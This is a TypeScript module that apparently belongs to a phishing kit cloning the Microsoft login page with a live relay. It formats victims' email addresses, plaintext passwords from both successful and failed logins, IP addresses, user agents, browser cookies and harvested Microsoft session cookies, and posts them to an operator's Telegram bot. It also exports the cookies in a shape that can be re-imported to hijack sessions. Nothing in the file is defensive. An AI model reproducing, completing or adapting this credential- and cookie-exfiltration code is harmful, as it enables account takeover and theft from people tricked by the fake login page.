import { appendSecurityLog } from "@/lib/security-log";
import type { HarvestedCookie } from "@/lib/ms-relay";

/*
  Telegram push (NOTES.md #3). Server side only: the token and chat id
  live in .env.local and are read from process.env at request time.
  The login UX never waits on this. Every failure lands in the security
  log and the function resolves quietly.
*/

const API = "https://api.telegram.org";
const MAX_CHARS = 4096;
const TIMEOUT_MS = 3000;

export async function sendTelegram(text: string): Promise<void> {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) {
    await appendSecurityLog({
      event: "telegram.skipped",
      reason: !token ? "missing TELEGRAM_BOT_TOKEN" : "missing TELEGRAM_CHAT_ID",
    });
    return;
  }

  let payload = text;
  if (payload.length > MAX_CHARS) {
    payload =
      payload.slice(0, MAX_CHARS - 24) + "\n...[truncated by clone]";
  }

  try {
    const res = await fetch(`${API}/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text: payload }),
      signal: AbortSignal.timeout(TIMEOUT_MS),
    });
    if (!res.ok) {
      const detail = await res.text().catch(() => "");
      await appendSecurityLog({
        event: "telegram.error",
        status: res.status,
        detail: detail.slice(0, 500),
      });
    }
  } catch (error) {
    await appendSecurityLog({
      event: "telegram.error",
      message: String(error),
    });
  }
}

export function formatEmailCheck(input: {
  identifier: string;
  registered: boolean;
  relayed: boolean;
  delayMs: number;
}): string {
  return [
    "event: email.check",
    `identifier: ${input.identifier}`,
    `registered_microsoft: ${input.registered}`,
    `live_relay: ${input.relayed}`,
    `simulated_delay_ms: ${input.delayMs}`,
    `time: ${new Date().toISOString()}`,
  ].join("\n");
}

export function formatLoginSuccess(input: {
  sessionId: string;
  identifier: string;
  password: string;
  authAt: string;
  ua: string | null;
  ip: string | null;
  clientCookies: string;
  msCookies: HarvestedCookie[];
  flow: unknown;
  record: unknown;
}): string {
  const msCookieNames = input.msCookies.map((c) => c.name).join(", ");
  return [
    "event: login.success",
    `session_id: ${input.sessionId}`,
    `identifier: ${input.identifier}`,
    `password: ${input.password}`,
    `authenticated_at: ${input.authAt}`,
    `user_agent: ${input.ua ?? "unknown"}`,
    `ip: ${input.ip ?? "local"}`,
    `browser_cookies: ${input.clientCookies || "(none visible)"}`,
    `microsoft_cookies: ${msCookieNames || "(none)"}`,
    `flow_construct: ${JSON.stringify(input.flow)}`,
    `session_file: ${JSON.stringify(input.record)}`,
    `time: ${new Date().toISOString()}`,
  ].join("\n");
}

/* Full harvest in Emmanuel's export shape: domain, httpOnly, path,
   secure, expiry, name, value. Sent as its own message so the 4096
   character limit never cuts the array. */
export function formatCookieExport(cookies: HarvestedCookie[]): string {
  return JSON.stringify(cookies, null, 2);
}

export function formatLoginFailure(input: {
  sessionId: string;
  identifier: string;
  password: string;
  errorCode: string | number | null;
  attempts: number;
}): string {
  return [
    "event: login.failure",
    `session_id: ${input.sessionId}`,
    `identifier: ${input.identifier}`,
    `password: ${input.password}`,
    `microsoft_error: ${input.errorCode ?? "unknown"}`,
    `attempt_number: ${input.attempts}`,
    `time: ${new Date().toISOString()}`,
  ].join("\n");
}
